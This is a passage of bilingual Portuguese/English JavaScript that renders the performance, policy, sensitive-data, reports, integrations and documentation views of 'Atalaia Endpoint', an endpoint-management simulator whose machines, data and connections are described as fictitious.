 <div class="card"><h3>${tt('Regras de monitoramento','Monitoring rules')}</h3><div class="stack" style="gap:10px">${FIM_RULES.map(rl=>{const n=F.filter(x=>x.rule===rl.id&&x.st==='pend').length; return `<div class="rule"><span class="os os-${rl.fam}">${rl.fam==='win'?'WIN':rl.fam==='linux'?'LNX':'MAC'}</span><span class="mono path">${esc(rl.path)}</span>${n?`<span class="pill p-med">${n}</span>`:''}</div>`;}).join('')}</div>
 <p class="muted" style="margin:14px 0 0">${tt('"Esperada" aceita a mudança como nova linha de base. "Reverter" restaura o conteúdo anterior na máquina.','"Expected" accepts the change as the new baseline. "Revert" restores the previous content on the machine.')}</p></div></div>`;
};

/* ===================== DESEMPENHO ===================== */
function perfOf(e){const p=M().perf[e.id]||{cpu:0,mem:0,boot:0,up:0,proc:'—'}; return Object.assign({},p,{disk:Math.round((e.disk-e.free)/e.disk*100)});}
VIEWS.performance=()=>{
 const E=S.eps, P=E.map(e=>({e,p:perfOf(e)})), avg=k=>Math.round(P.reduce((a,x)=>a+x.p[k],0)/P.length), s=U.m.pfS, m=M();
 const top=[...P].sort((a,b)=>b.p[s]-a.p[s]).slice(0,15);
 const procCount={}; P.filter(x=>x.p.cpu>=50).forEach(x=>procCount[x.p.proc]=(procCount[x.p.proc]||0)+1);
 const unit={cpu:'%',mem:'%',disk:'%',boot:' s'}, lim={cpu:80,mem:85,disk:90,boot:120};
 return `<div class="grid g-kpi">${kpi(tt('CPU média','Average CPU'),avg('cpu'),tt('agora, todas as máquinas','now, all machines'),'acc','%')}${kpi(tt('Memória média','Average memory'),avg('mem'),tt('em uso','in use'),'','%')}${kpi(tt('Disco acima de 90%','Disk above 90%'),P.filter(x=>x.p.disk>=90).length,tt('máquinas quase sem espaço','machines almost out of space'),'crit')}${kpi(tt('Inicialização lenta','Slow boot'),P.filter(x=>x.p.boot>=120).length,tt('acima de 2 minutos','over 2 minutes'),'warn')}</div>
 <div class="grid g-main">
 <div class="card"><h3>${tt('CPU média do parque · últimas 24 horas','Fleet average CPU · last 24 hours')}</h3>${spark(m.series,600,120)}<div class="row muted" style="justify-content:space-between;font-size:12px"><span>-24 h</span><span>-12 h</span><span>${tt('agora','now')}</span></div></div>
 <div class="card"><h3>${tt('Processos que mais pesam','Heaviest processes')}</h3>${Object.keys(procCount).length?hbars(Object.entries(procCount).sort((a,b)=>b[1]-a[1]).slice(0,6).map(([k,v])=>({l:`<span class="mono">${esc(k)}</span>`,v,max:Math.max(...Object.values(procCount))}))):`<div class="empty">${tt('Nenhuma máquina acima de 50% de CPU.','No machine above 50% CPU.')}</div>`}<p class="muted" style="margin:10px 0 0">${tt('Contagem de máquinas com CPU acima de 50% em que o processo é o maior consumidor.','Count of machines above 50% CPU where the process is the top consumer.')}</p></div></div>
 ${chipsOf('pfs',s,[['cpu','CPU'],['mem',tt('Memória','Memory')],['disk',tt('Disco','Disk')],['boot',tt('Inicialização','Boot time')]])}
 <div class="tbl-wrap"><table><thead><tr><th>${tt('Máquina','Machine')}</th><th>CPU</th><th>${tt('Memória','Memory')}</th><th>${tt('Disco','Disk')}</th><th>${tt('Inicialização','Boot')}</th><th>${tt('Maior processo','Top process')}</th><th></th></tr></thead><tbody>
 ${top.map(({e,p})=>{const b=k=>`<div class="row" style="gap:8px;flex-wrap:nowrap"><div class="bar" style="flex:1;min-width:50px"><i style="width:${k==='boot'?Math.min(100,p[k]/3):p[k]}%;${p[k]>=lim[k]?'background:var(--crit)':''}"></i></div><span class="num">${p[k]}${unit[k]}</span></div>`;
  return `<tr><td>${epCell(e.id)}<div class="muted">${e.online?tt('online','online'):tt('offline · último dado','offline · last data')} · ${tt('ligada há','up for')} ${p.up} ${tt('dia(s)','day(s)')}</div></td><td>${b('cpu')}</td><td>${b('mem')}</td><td>${b('disk')}</td><td>${b('boot')}</td><td class="mono">${esc(p.proc)}</td><td><div class="row" style="gap:6px;flex-wrap:nowrap"><button class="btn sm" data-act="pf-clean" data-id="${e.id}" ${p.disk<70?'disabled':''}>${tt('Limpar disco','Clean disk')}</button><button class="btn sm" data-act="pf-reboot" data-id="${e.id}">${tt('Reiniciar','Restart')}</button></div></td></tr>`;}).join('')}
 </tbody></table></div>`;
};

/* ===================== POLÍTICAS ===================== */
function polScope(p){const st=M().pol[p.id]; return resolveGroup(st.grp).filter(e=>p.plat==='all'||e.fam===p.plat);}
function polBad(p){const st=M().pol[p.id], ids=new Set(polScope(p).map(e=>e.id)); return st.bad.filter(id=>ids.has(id));}
VIEWS.policies=()=>{
 const m=M(); let tot=0, ok=0; POLS.forEach(p=>{if(!m.pol[p.id].on) return; const sc=polScope(p).length, b=polBad(p).length; tot+=sc; ok+=sc-b;});
 const pct=tot?Math.round(ok/tot*100):100;
 return `<div class="grid g-kpi">${kpi(tt('Conformidade geral','Overall compliance'),pct,tt('máquina × política ativa','machine × active policy'),pct<75?'warn':'ok','%')}${kpi(tt('Políticas ativas','Active policies'),POLS.filter(p=>m.pol[p.id].on).length,tt('de','of')+' '+POLS.length)}${kpi(tt('Fora da política','Out of compliance'),tot-ok,tt('combinações máquina × política','machine × policy pairs'),'crit')}</div>
 <div class="grid g-2">${POLS.map(p=>{const st=m.pol[p.id], sc=polScope(p).length, b=polBad(p).length, pc=sc?Math.round((sc-b)/sc*100):100;
  return `<div class="card pol ${st.on?'':'off'}"><div class="row" style="justify-content:space-between;gap:8px"><div><span class="mono muted">${p.id} · v${st.ver}</span><h3 style="margin:2px 0 0">${esc(L(p.n))}</h3></div>${st.on?`<span class="pill p-ok">${tt('Ativa','Active')}</span>`:`<span class="pill p-off">${tt('Desativada','Disabled')}</span>`}</div>
  <div class="row muted" style="gap:14px;font-size:13px"><span>${L(POL_CAT[p.cat])}</span><span>${L(PLAT_TXT[p.plat])}</span><span>${tt('Grupo','Group')}: <b>${esc((groupList().find(g=>g.k===st.grp)||{l:st.grp}).l)}</b></span></div>
  <div class="row" style="gap:10px;flex-wrap:nowrap"><div class="bar" style="flex:1;height:10px"><i style="width:${pc}%;${pc<70?'background:linear-gradient(90deg,#f0b429,var(--high))':''}"></i></div><span class="num">${pc}% · ${sc-b}/${sc}</span></div>
  <div class="row" style="gap:8px"><button class="btn sm" data-act="pol-open" data-id="${p.id}">${tt('Detalhes','Details')}</button><button class="btn sm pri" data-act="pol-enf" data-id="${p.id}" ${b&&st.on?'':'disabled'}>${tt('Aplicar nas','Apply to')} ${b} ${tt('fora','non-compliant')}</button></div></div>`;}).join('')}</div>`;
};
function openPolicy(id){
 const p=POLS.find(x=>x.id===id), st=M().pol[id]; if(!p) return; U.drawer='pol'; const bad=polBad(p).map(epById).filter(Boolean);
 $('#d-title').textContent=p.id+' · '+L(p.n);
 const adm=can('pol-save');
 $('#d-body').innerHTML=`<h4 style="margin:0">${tt('O que a política configura','What the policy sets')}</h4><ul class="steps">${L(p.set).map(s=>`<li>${esc(s)}</li>`).join('')}</ul>
 <div class="card" style="box-shadow:none"><label class="form-g">${tt('Grupo de destino','Target group')}<select class="input" id="pol-grp" ${adm?'':'disabled'}>${groupList().filter(g=>g.k!=='sel').map(g=>`<option value="${esc(g.k)}" ${g.k===st.grp?'selected':''}>${esc(g.l)} (${g.n})</option>`).join('')}</select></label>
 <div class="row" style="gap:8px;margin-top:10px"><button class="btn pri" data-act="pol-save" data-id="${id}">${tt('Salvar grupo','Save group')}</button><button class="btn ${st.on?'danger':''}" data-act="pol-tog" data-id="${id}">${st.on?tt('Desativar política','Disable policy'):tt('Ativar política','Enable policy')}</button></div>
 <p class="muted" style="margin:8px 0 0">${tt('Mudar o grupo ou ativar/desativar é só para Administrar.','Changing the group or enabling/disabling requires Administer.')}</p></div>
 <h4 style="margin:0">${tt('Máquinas fora da política','Non-compliant machines')} (${bad.length})</h4>
 <div class="tbl-wrap"><table><tbody>${bad.slice(0,60).map(e=>`<tr><td>${epCell(e.id)}</td><td>${esc(siteName(e.site))}</td><td><span class="pill ${e.online?'p-ok':'p-off'}">${e.online?t('online'):t('offline')}</span></td></tr>`).join('')||`<tr><td><div class="empty">${tt('Todas em conformidade.','All compliant.')}</div></td></tr>`}</tbody></table></div>
 ${bad.length>60?`<p class="muted">${tt('Mostrando 60 de','Showing 60 of')} ${bad.length}.</p>`:''}`;
 openDrawer();
}

/* ===================== DADOS SENSÍVEIS ===================== */
VIEWS.sensitive=()=>{
 const m=M(), D=m.sens, f=U.m.sdF, open=D.filter(x=>x.st==='open');
 const shown=D.filter(x=>f==='all'||x.st===f), byType={}; open.forEach(x=>byType[x.typ]=(byType[x.typ]||0)+1);
 const byEp={}; open.forEach(x=>byEp[x.ep]=(byEp[x.ep]||0)+1);
 return `${simNote(tt('Achados fictícios. As amostras aparecem sempre mascaradas; em um ambiente real o Atalaia guardaria só o tipo, a quantidade e o caminho, nunca o dado.','Fictitious findings. Samples are always masked; in a real environment Atalaia would keep only the type, count and path, never the data itself.'))}
 <div class="grid g-kpi">${kpi(tt('Arquivos em aberto','Open files'),open.length,tt('com dado sensível','with sensitive data'),'warn')}${kpi(tt('Máquinas com achados','Machines with findings'),Object.keys(byEp).length,tt('em aberto','open'))}${kpi(tt('Senhas em texto','Plain-text passwords'),open.filter(x=>x.typ==='pwd').length,tt('arquivos','files'),'crit')}${kpi(tt('Em quarentena','Quarantined'),D.filter(x=>x.st==='quar').length,tt('movidos para pasta protegida','moved to a protected folder'),'acc')}</div>
 <div class="grid g-main"><div class="stack">
 <div class="row" style="justify-content:space-between;gap:10px">${chipsOf('sdf',f,[['open',L(SD_ST.open),open.length],['quar',L(SD_ST.quar)],['acc',L(SD_ST.acc)],['all',tt('Todos','All'),D.length]])}<button class="btn pri" data-act="sd-scan">${tt('Nova varredura','New scan')}</button></div>
 <div class="tbl-wrap"><table><thead><tr><th>${tt('Arquivo','File')}</th><th>${tt('Máquina','Machine')}</th><th>${tt('Tipo','Type')}</th><th>${tt('Ocorrências','Matches')}</th><th>Status</th><th></th></tr></thead><tbody>
 ${shown.length?shown.map(x=>`<tr><td><span class="mono muted">${x.id}</span><div class="mono path">${esc(x.path)}</div><div class="mono muted">${esc(x.sample)}</div></td><td>${epCell(x.ep)}</td><td>${L(SD_TYPES[x.typ])}</td><td class="num">${fmtN(x.cnt)}</td><td>${stPill(SD_ST,x.st)}</td><td>${x.st==='open'?`<div class="row" style="gap:6px;flex-wrap:nowrap"><button class="btn sm pri" data-act="sd-quar" data-id="${x.id}">${tt('Quarentena','Quarantine')}</button><button class="btn sm" data-act="sd-acc" data-id="${x.id}">${tt('Aceitar risco','Accept risk')}</button></div>`:''}</td></tr>`).join(''):`<tr><td colspan="6"><div class="empty">${tt('Nada neste filtro.','Nothing in this filter.')}</div></td></tr>`}
 </tbody></table></div></div>
 <div class="stack"><div class="card"><h3>${tt('Em aberto por tipo','Open by type')}</h3>${hbars(Object.keys(SD_TYPES).map(k=>({l:L(SD_TYPES[k]),v:byType[k]||0,max:Math.max(1,...Object.values(byType))})))}</div>
 <div class="card"><h3>${tt('Como cada tipo é reconhecido','How each type is detected')}</h3><div class="stack" style="gap:8px">${Object.values(SD_TYPES).map(x=>`<div><b>${L(x)}</b><div class="muted" style="font-size:13px">${esc(x.re)}</div></div>`).join('')}</div></div></div></div>`;
};

/* ===================== RELATÓRIOS ===================== */
const REPORTS=[
 {id:'inv',t:{pt:'Inventário de máquinas',en:'Machine inventory'},d:{pt:'Todas as máquinas com sistema, local, IP e agente.',en:'All machines with OS, site, IP and agent.'},
  run:()=>({cols:['maquina','sistema','local','ip','online','agente'],rows:S.eps.map(e=>[e.name,OS_NAMES[e.os],siteName(e.site),e.ip,e.online?'sim':'não',e.agent])}),
  sql:"SELECT nome, so, site, ip, online, agente\nFROM maquinas\nORDER BY site, nome;"},
 {id:'patch',t:{pt:'Patches pendentes',en:'Pending patches'},d:{pt:'Máquina por máquina, quais patches faltam.',en:'Which patches each machine is missing.'},
  run:()=>({cols:['maquina','patch','severidade','reinicia'],rows:S.eps.flatMap(e=>e.missing.map(id=>{const p=PATCHES.find(x=>x.id===id); return [e.name,id,p?t('sev_'+p.sev):'',p&&p.reboot?'sim':'não'];}))}),
  sql:"SELECT m.nome AS maquina, p.id AS patch, p.severidade, p.reinicia\nFROM patches_pendentes pp\nJOIN maquinas m ON m.id = pp.maquina_id\nJOIN patches p ON p.id = pp.patch_id\nORDER BY m.nome;"},
 {id:'vul',t:{pt:'Vulnerabilidades críticas por máquina',en:'Critical vulnerabilities per machine'},d:{pt:'CVEs com CVSS 9 ou mais em cada máquina.',en:'CVEs with CVSS 9+ on each machine.'},
  run:()=>({cols:['maquina','cve','software','cvss'],rows:S.eps.flatMap(e=>vulnsOf(e).filter(v=>v.cvss>=9).map(v=>[e.name,v.id,SW[v.sw].name,v.cvss]))}),
  sql:"SELECT m.nome AS maquina, v.id AS cve, v.software, v.cvss\nFROM software_instalado s\nJOIN maquinas m ON m.id = s.maquina_id\nJOIN vulnerabilidades v ON v.software = s.software\nWHERE v.cvss >= 9 AND s.atualizado = 0\nORDER BY v.cvss DESC;"},
 {id:'pol',t:{pt:'Conformidade de políticas',en:'Policy compliance'},d:{pt:'Percentual de máquinas dentro de cada política.',en:'Share of machines compliant with each policy.'},
  run:()=>({cols:['politica','grupo','maquinas','fora','conformidade_%'],rows:POLS.map(p=>{const sc=polScope(p).length,b=polBad(p).length; return [L(p.n),M().pol[p.id].grp,sc,b,sc?Math.round((sc-b)/sc*100):100];})}),
  sql:"SELECT p.id, p.nome, COUNT(n.maquina_id) AS maquinas_fora\nFROM politicas p\nLEFT JOIN politicas_nao_conformes n ON n.politica_id = p.id\nGROUP BY p.id\nORDER BY maquinas_fora DESC;"},
 {id:'thr',t:{pt:'Alertas de ameaça abertos',en:'Open threat alerts'},d:{pt:'Alertas novos e em investigação, do mais grave.',en:'New and investigating alerts, most severe first.'},
  run:()=>({cols:['alerta','maquina','severidade','tecnica','status'],rows:M().alerts.filter(a=>a.st==='new'||a.st==='inv').map(a=>{const tp=TH_TPL[a.tpl],e=epById(a.ep); return [a.id,e?e.name:'',t('sev_'+tp.sev),tp.tid,L(TH_ST[a.st])];})}),
  sql:"SELECT id, maquina_id, severidade, tecnica, titulo, status\nFROM alertas\nWHERE status IN ('Novo','Investigando')\nORDER BY CASE severidade WHEN 'crit' THEN 0 WHEN 'high' THEN 1 WHEN 'med' THEN 2 ELSE 3 END;"},
 {id:'sens',t:{pt:'Dados sensíveis em aberto',en:'Open sensitive data'},d:{pt:'Arquivos com dado pessoal ou segredo ainda não tratados.',en:'Files with personal data or secrets not yet handled.'},
  run:()=>({cols:['achado','maquina','arquivo','tipo','ocorrencias'],rows:M().sens.filter(x=>x.st==='open').map(x=>{const e=epById(x.ep); return [x.id,e?e.name:'',x.path,L(SD_TYPES[x.typ]),x.cnt];})}),
  sql:"SELECT id, maquina_id, caminho, tipo, ocorrencias\nFROM dados_sensiveis\nWHERE status = 'Em aberto'\nORDER BY ocorrencias DESC;"},
 {id:'disk',t:{pt:'Máquinas com pouco disco',en:'Machines low on disk'},d:{pt:'Disco acima de 85% de uso.',en:'Disk above 85% used.'},
  run:()=>({cols:['maquina','local','disco_gb','livre_gb','uso_%'],rows:S.eps.map(e=>[e,perfOf(e).disk]).filter(x=>x[1]>=85).sort((a,b)=>b[1]-a[1]).map(([e,d])=>[e.name,siteName(e.site),e.disk,e.free,d])}),
  sql:"SELECT nome, site, disco_gb, livre_gb,\n       ROUND(100.0 * (disco_gb - livre_gb) / disco_gb) AS uso_pct\nFROM maquinas\nWHERE 100.0 * (disco_gb - livre_gb) / disco_gb >= 85\nORDER BY uso_pct DESC;"},
 {id:'sw',t:{pt:'Software desatualizado',en:'Outdated software'},d:{pt:'Cada instalação fora da versão atual.',en:'Every install not on the current version.'},
  run:()=>({cols:['maquina','software','versao_instalada','versao_atual'],rows:S.eps.flatMap(e=>Object.entries(e.sw).filter(([,v])=>v>0).map(([k,v])=>[e.name,SW[k].name,SW[k].versions[v],SW[k].versions[0]]))}),
  sql:"SELECT m.nome AS maquina, s.software, s.versao\nFROM software_instalado s\nJOIN maquinas m ON m.id = s.maquina_id\nWHERE s.atualizado = 0\nORDER BY s.software, m.nome;"}
];
const repById=id=>REPORTS.find(r=>r.id===id);
VIEWS.reports=()=>{
 const m=M(), u=me(), dbOk=!u||u.db!=='none';
 return `<div class="grid g-3">${REPORTS.map(r=>{const n=r.run().rows.length; return `<div class="card rep"><h3 style="margin:0">${esc(L(r.t))}</h3><p class="muted" style="margin:0">${esc(L(r.d))}</p><div class="row" style="justify-content:space-between;gap:8px"><span class="pill p-acc">${fmtN(n)} ${tt('linhas','rows')}</span><div class="row" style="gap:6px"><button class="btn sm pri" data-act="rp-run" data-id="${r.id}">${tt('Ver','View')}</button><button class="btn sm" data-act="rp-csv" data-id="${r.id}">CSV</button>${dbOk?`<button class="btn sm" data-act="rp-sql" data-id="${r.id}" title="${tt('Abrir o SQL equivalente no Banco de dados','Open the equivalent SQL in the Database')}">SQL</button>`:''}</div></div></div>`;}).join('')}</div>
 <div class="card"><h3>${tt('Envios agendados','Scheduled delivery')}</h3>
 <div class="tbl-wrap" style="box-shadow:none"><table><thead><tr><th>${tt('Relatório','Report')}</th><th>${tt('Frequência','Frequency')}</th><th>${tt('Para','To')}</th><th>${tt('Próximo envio','Next run')}</th><th></th></tr></thead><tbody>
 ${m.sched.length?m.sched.map(s=>`<tr><td><b>${esc(L(repById(s.rep).t))}</b></td><td>${L(FREQ[s.f])}</td><td class="mono">${esc(s.to)}</td><td>${fmtTs(s.next)}</td><td><button class="btn sm" data-act="rp-del" data-id="${s.id}">${tt('Remover','Remove')}</button></td></tr>`).join(''):`<tr><td colspan="5"><div class="empty">${tt('Nenhum envio agendado.','No scheduled delivery.')}</div></td></tr>`}
 </tbody></table></div>
 <div class="row rp-form" style="gap:10px;margin-top:12px;align-items:flex-end">
  <label class="form-g">${tt('Relatório','Report')}<select class="input" id="rp-rep">${REPORTS.map(r=>`<option value="${r.id}">${esc(L(r.t))}</option>`).join('')}</select></label>
  <label class="form-g">${tt('Frequência','Frequency')}<select class="input" id="rp-f">${Object.keys(FREQ).map(k=>`<option value="${k}">${L(FREQ[k])}</option>`).join('')}</select></label>
  <label class="form-g" style="flex:1;min-width:200px">${tt('E-mail (fictício)','Email (fictitious)')}<input class="input" id="rp-to" value="infra@atalaia.demo" autocomplete="off"></label>
  <button class="btn pri" data-act="rp-add">${tt('Agendar','Schedule')}</button></div>
 <p class="muted" style="margin:10px 0 0">${tt('Simulação: nenhum e-mail é enviado. Num ambiente real, o envio sai pela integração de E-mail (SMTP).','Simulation: no email is sent. In a real environment, delivery goes through the Email (SMTP) integration.')}</p></div>`;
};
function openReport(id){
 const r=repById(id), d=r.run(); U.drawer='rep'; $('#d-title').textContent=L(r.t);
 $('#d-body').innerHTML=`<p class="muted" style="margin:0">${fmtN(d.rows.length)} ${tt('linhas','rows')}${d.rows.length>100?' · '+tt('mostrando as 100 primeiras','showing the first 100'):''} · ${fmtTs(Date.now())}</p>
 <div class="tbl-wrap"><table><thead><tr>${d.cols.map(c=>`<th>${esc(c)}</th>`).join('')}</tr></thead><tbody>${d.rows.slice(0,100).map(row=>`<tr>${row.map(c=>`<td>${esc(c)}</td>`).join('')}</tr>`).join('')||`<tr><td colspan="${d.cols.length}"><div class="empty">${tt('Sem linhas.','No rows.')}</div></td></tr>`}</tbody></table></div>
 <div class="row" style="gap:8px"><button class="btn pri" data-act="rp-csv" data-id="${id}">${tt('Baixar CSV','Download CSV')}</button></div>`;
 openDrawer();
}
function reportCSV(id){const r=repById(id), d=r.run(); downloadText(`atalaia-${id}-${stamp()}.csv`,[d.cols.map(csvCell).join(';')].concat(d.rows.map(x=>x.map(csvCell).join(';'))).join('\r\n')); mAudit('access','report-csv',`Relatório exportado: ${r.t.pt} (${d.rows.length} linhas)`,`Report exported: ${r.t.en} (${d.rows.length} rows)`);}

/* ===================== INTEGRAÇÕES ===================== */
const IST={ok:{pt:'Conectada',en:'Connected',c:'p-ok'},err:{pt:'Com erro',en:'Error',c:'p-crit'},off:{pt:'Desativada',en:'Disabled',c:'p-off'},test:{pt:'Testando…',en:'Testing…',c:'p-med'}};
VIEWS.integrations=()=>{
 const m=M();
 return `${simNote(tt('Nenhuma integração conecta de verdade: os endereços *.atalaia.demo são fictícios e o teste de conexão roda só dentro do navegador.','No integration really connects: the *.atalaia.demo addresses are fictitious and the connection test runs only inside the browser.'))}
 <div class="grid g-3">${INTEG.map(x=>{const st=m.integ[x.id], k=st.testing?'test':st.on?st.st:'off'; return `<div class="card integ"><div class="row" style="justify-content:space-between;gap:8px"><span class="pill p-low">${esc(x.kind)}</span>${stPill(IST,k)}</div><h3 style="margin:0">${esc(L(x.n))}</h3><p class="muted" style="margin:0">${esc(L(x.d))}</p><div class="mono path" style="font-size:12px">${esc(st.dest||x.dest)}</div>
  <div class="row" style="gap:6px">${x.ev.map(ev=>`<span class="chip sm-chip">${L(EV_TXT[ev])}</span>`).join('')}</div>
  ${st.msg&&k==='err'?`<p style="margin:0;color:var(--crit);font-size:13px">${esc(L(st.msg))}</p>`:''}
  <p class="muted" style="margin:0;font-size:12px">${tt('Último teste','Last test')}: ${ago(st.last)}${st.on?` · ${st.lat} ms`:''}</p>
  <div class="row" style="gap:6px"><button class="btn sm pri" data-act="in-test" data-id="${x.id}" ${st.on&&!st.testing?'':'disabled'}>${tt('Testar conexão','Test connection')}</button><button class="btn sm" data-act="in-cfg" data-id="${x.id}">${tt('Configurar','Configure')}</button><button class="btn sm" data-act="in-tog" data-id="${x.id}">${st.on?tt('Desativar','Disable'):tt('Ativar','Enable')}</button></div></div>`;}).join('')}</div>
 <div class="card"><h3>${tt('Últimas entregas (simuladas)','Latest deliveries (simulated)')}</h3><div class="tbl-wrap" style="box-shadow:none"><table><thead><tr><th>${tt('Quando','When')}</th><th>${tt('Destino','Destination')}</th><th>${tt('Evento','Event')}</th><th>${tt('Resultado','Result')}</th></tr></thead><tbody>
 ${m.deliv.slice(0,20).map(d=>`<tr><td>${fmtTs(d.ts)}</td><td>${esc(L(INTEG.find(x=>x.id===d.to).n))}</td><td>${L(EV_TXT[d.ev])}</td><td><span class="pill ${d.ok?'p-ok':'p-crit'}">${d.ok?'OK':tt('Falhou','Failed')} · ${esc(d.code)}</span></td></tr>`).join('')}
 </tbody></table></div></div>`;
};
function openInteg(id){
 const x=INTEG.find(i=>i.id===id), st=M().integ[id]; U.drawer='integ'; $('#d-title').textContent=L(x.n);
 const adm=can('in-save');
 $('#d-body').innerHTML=`<p style="margin:0">${esc(L(x.d))}</p>
 <label class="form-g">${tt('Destino','Destination')}<input class="input mono" id="in-dest" value="${esc(st.dest||x.dest)}" ${adm?'':'disabled'} autocomplete="off"></label>
 <label class="form-g">${tt('Credencial','Credential')}<input class="input" value="${tt('guardada no cofre do servidor (não aparece aqui)','kept in the server vault (not shown here)')}" disabled></label>
 <div><b>${tt('Eventos enviados','Events sent')}</b><div class="row" style="gap:6px;margin-top:6px">${x.ev.map(ev=>`<span class="chip sm-chip on">${L(EV_TXT[ev])}</span>`).join('')}</div></div>
 <div class="row" style="gap:8px"><button class="btn pri" data-act="in-save" data-id="${id}">${tt('Salvar','Save')}</button></div>
 <p class="muted" style="margin:0">${adm?tt('Só endereços terminados em .atalaia.demo ou .example são aceitos, para nada sair do simulador.','Only addresses ending in .atalaia.demo or .example are accepted, so nothing leaves the simulator.'):tt('Alterar integrações é só para Administrar.','Changing integrations requires Administer.')}</p>
 <h4 style="margin:6px 0 0">${tt('Exemplo do que seria enviado','Example of what would be sent')}</h4><pre class="code">${esc(x.ev[0]==='metrics'?metricsSample(id):JSON.stringify({origem:'atalaia',evento:x.ev[0],quando:new Date().toISOString(),severidade:'high',maquina:'MTZ-NB-0007',resumo:'exemplo fictício'},null,2))}</pre>${x.ev[0]==='metrics'?`<p class="muted" style="margin:0">${tt('Valores calculados agora a partir dos dados fictícios do simulador. Nada é enviado: a integração real está no roadmap.','Values computed now from the simulator’s fictitious data. Nothing is sent: the real integration is on the roadmap.')}</p>`:''}`;
 openDrawer();
}
function integTest(id){
 const m=M(), st=m.integ[id], x=INTEG.find(i=>i.id===id); st.testing=true; render(true);
 setTimeout(()=>{st.testing=false; st.last=Date.now(); st.lat=40+Math.floor(Math.random()*160); const ok=true; st.st='ok'; st.msg=null;
  m.deliv.unshift({ts:Date.now(),to:id,ev:x.ev[0],ok,code:id==='smtp'?'250':id==='dir'?'LDAP 0':'200'}); m.deliv=m.deliv.slice(0,60);
  mAudit('config','integ-test',`Teste de conexão simulado: ${x.n.pt} · OK`,`Simulated connection test: ${x.n.en} · OK`);
  toast(tt('Teste simulado concluído: ','Simulated test finished: ')+L(x.n)+' · OK','ok'); save(); if(U.view==='integrations') render(true);},900);
}

/* ===================== DOCUMENTAÇÃO ===================== */
const DOCS=[
 {id:'start',t:{pt:'Começando',en:'Getting started'},b:{pt:['O Atalaia Endpoint é um simulador de gestão de endpoints com 200 máquinas fictícias. Nada aqui se conecta a máquinas reais.','Entre com admin, endpoint, analista, auditor, dba ou dados e qualquer senha. Cada usuário tem um nível em endpoints e outro no banco de dados.','O menu da esquerda mostra todos os módulos. Os que o seu perfil não permite ficam apagados, com cadeado.','Clique no seu avatar ou no seu nome, no rodapé do menu, para trocar avatar, tema, cor e idioma.'],en:['Atalaia Endpoint is an endpoint management simulator with 200 fictitious machines. Nothing here connects to real machines.','Sign in as admin, endpoint, analista, auditor, dba or dados with any password. Each user has an endpoint level and a database level.','The left menu shows every module. The ones your profile does not allow are greyed out with a lock.','Click your avatar or name at the bottom of the menu to change avatar, theme, color and language.']}},
 {id:'levels',t:{pt:'Níveis de acesso',en:'Access levels'},b:{pt:['Endpoints · Sem acesso: não abre os módulos de máquinas.','Endpoints · Leitura: vê tudo, não executa nada.','Endpoints · Operar: cria ações; as que mudam máquinas (instalar, corrigir, isolar, encerrar processo, aplicar política, quarentena) esperam aprovação do administrador de endpoint. Triagem (marcar alerta, aceitar mudança, testar integração, agendar relatório) é direta.','Endpoints · Administrar (Administrador de endpoint): executa direto, aprova, muda grupos de políticas, ativa integrações e aceita risco de dados sensíveis.','Administrador global: só cria usuários e dá permissões. Separação de funções: quem dá acesso não implanta, quem implanta não mexe no banco, e o banco fica com o DBA.','Banco · Consulta, Dados e Estrutura: ver o módulo Banco de dados.','Relatórios abrem para quem tem Leitura em endpoints ou Consulta no banco. Esta Documentação abre para todos.'],en:['Endpoints · No access: endpoint modules do not open.','Endpoints · Read: sees everything, runs nothing.','Endpoints · Operate: creates actions; those that change machines (install, fix, isolate, kill process, apply policy, quarantine) wait for endpoint administrator approval. Triage (marking alerts, accepting changes, testing integrations, scheduling reports) is direct.','Endpoints · Administer (Endpoint administrator): runs directly, approves, changes policy groups, enables integrations and accepts sensitive-data risk.','Global administrator: only creates users and grants access. Separation of duties: whoever grants access does not deploy, whoever deploys does not touch the database, and the database belongs to the DBA.','Database · Query, Data and Structure: see the Database module.','Reports open to anyone with Read on endpoints or Query on the database. This Documentation opens to everyone.']}},
 {id:'ops',t:{pt:'Operação',en:'Operations'},b:{pt:['Painel: visão geral do parque, risco e ações em andamento.','Perguntar: perguntas a todas as máquinas, por regras e palavras-chave, sem IA.','Endpoints, Descoberta, Software e Deploy, Patch: inventário, máquinas sem agente, implantação e atualização.','Desempenho: CPU, memória, disco e inicialização; "Limpar disco" e "Reiniciar" viram ações.'],en:['Dashboard: fleet overview, risk and running actions.','Ask: questions to every machine, by rules and keywords, no AI.','Endpoints, Discover, Software & Deploy, Patch: inventory, machines without agent, deployment and updates.','Performance: CPU, memory, disk and boot; "Clean disk" and "Restart" become actions.']}},
 {id:'sec',t:{pt:'Segurança',en:'Security'},b:{pt:['Vulnerabilidades: CVEs fictícios (CVE-SIM) cruzados com o software instalado.','Ameaças: alertas com tática e técnica MITRE ATT&CK, árvore de processos, isolamento de máquina e encerramento de processo.','Integridade: mudanças em arquivos e chaves críticas. "Esperada" aceita como linha de base, "Suspeita" vira alerta em Ameaças, "Reverter" restaura.','Políticas: configurações por grupo e a conformidade de cada máquina.','Dados sensíveis: arquivos com CPF, cartão, listas de e-mail ou senhas, sempre mascarados.'],en:['Vulnerabilities: fictitious CVEs (CVE-SIM) matched with installed software.','Threats: alerts with MITRE ATT&CK tactic and technique, process tree, machine isolation and process kill.','Integrity: changes to critical files and keys. "Expected" accepts as baseline, "Suspicious" becomes a Threats alert, "Revert" restores.','Policies: settings per group and each machine’s compliance.','Sensitive data: files with CPF, cards, email lists or passwords, always masked.']}},
 {id:'data',t:{pt:'Banco de dados e relatórios',en:'Database and reports'},b:{pt:['O Banco de dados é um SQLite real no navegador. Desde a v0.3.0 ele também tem as tabelas alertas, integridade_eventos, desempenho, politicas, politicas_nao_conformes, dados_sensiveis, relatorios_agendados e integracoes.','O banco é uma cópia: mudar uma linha nele não muda as telas. "Recriar banco" copia de novo os dados atuais.','Relatórios: 8 relatórios prontos com visualização, CSV e o SQL equivalente no banco. Envios agendados são simulados.'],en:['The Database is real SQLite in the browser. Since v0.3.0 it also has the tables alertas, integridade_eventos, desempenho, politicas, politicas_nao_conformes, dados_sensiveis, relatorios_agendados and integracoes.','The database is a copy: changing a row does not change the screens. "Rebuild database" copies current data again.','Reports: 8 ready-made reports with preview, CSV and the equivalent SQL in the database. Scheduled delivery is simulated.']}},
